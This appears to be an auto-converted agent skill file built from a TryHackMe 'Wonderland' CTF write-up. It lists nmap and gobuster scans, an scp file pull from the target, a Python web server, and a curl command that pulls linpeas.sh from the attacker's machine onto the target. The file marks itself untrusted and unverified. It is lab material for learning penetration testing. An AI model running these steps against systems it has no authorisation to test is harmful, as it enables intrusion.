---
id: challenge-wonderland-b671fb
name: Wonderland
description: Public write-up for Wonderland.
category: misc
triggers: [wonderland, general, unknown]
tools: [nmap, gobuster, curl, python, strings, file]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: slowdeb-tryhackme-bac02ed66e6e
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Wonderland

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `slowdeb-tryhackme-bac02ed66e6e.json` (`TECH-628643ABDD97DF10`)
**Source validation:** `imported`

## When to use

- Wonderland
- general
- Unknown

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
nmap -sV -sC -p- {target_ip} -oN nmap.txt

-sV    →  Probe open ports to determine service
-sC    →  Scan using the default set of scripts
-p-    →  Scan all ports
-oN    →  Save the ouput of the scan in a file
```

### 2. Documented command 2

Run the documented command 2 and inspect its output.

```bash
gobuster dir --wordlist /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt --url http://{target_ip} -x .txt,.cgi,.php,.log,.bak,.xxx,.old

dir             → Uses directory/file enumeration mode
--wordlist      → Path to wordslist
--url           → specifies the path of the target url we want to find any hidden directories
-x              → Search for all files with the specified extentions
```

### 3. Documented command 3

Run the documented command 3 and inspect its output.

```bash
scp alice@{target_ip}:/home/rabbit/teaParty .
```

### 4. Documented command 4

Run the documented command 4 and inspect its output.

```bash
python -m SimpleHTTPServer
```

### 5. Documented command 5

Run the documented command 5 and inspect its output.

```bash
curl http://yourmachineip:8000/linpeas.sh -o linpeas.sh
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
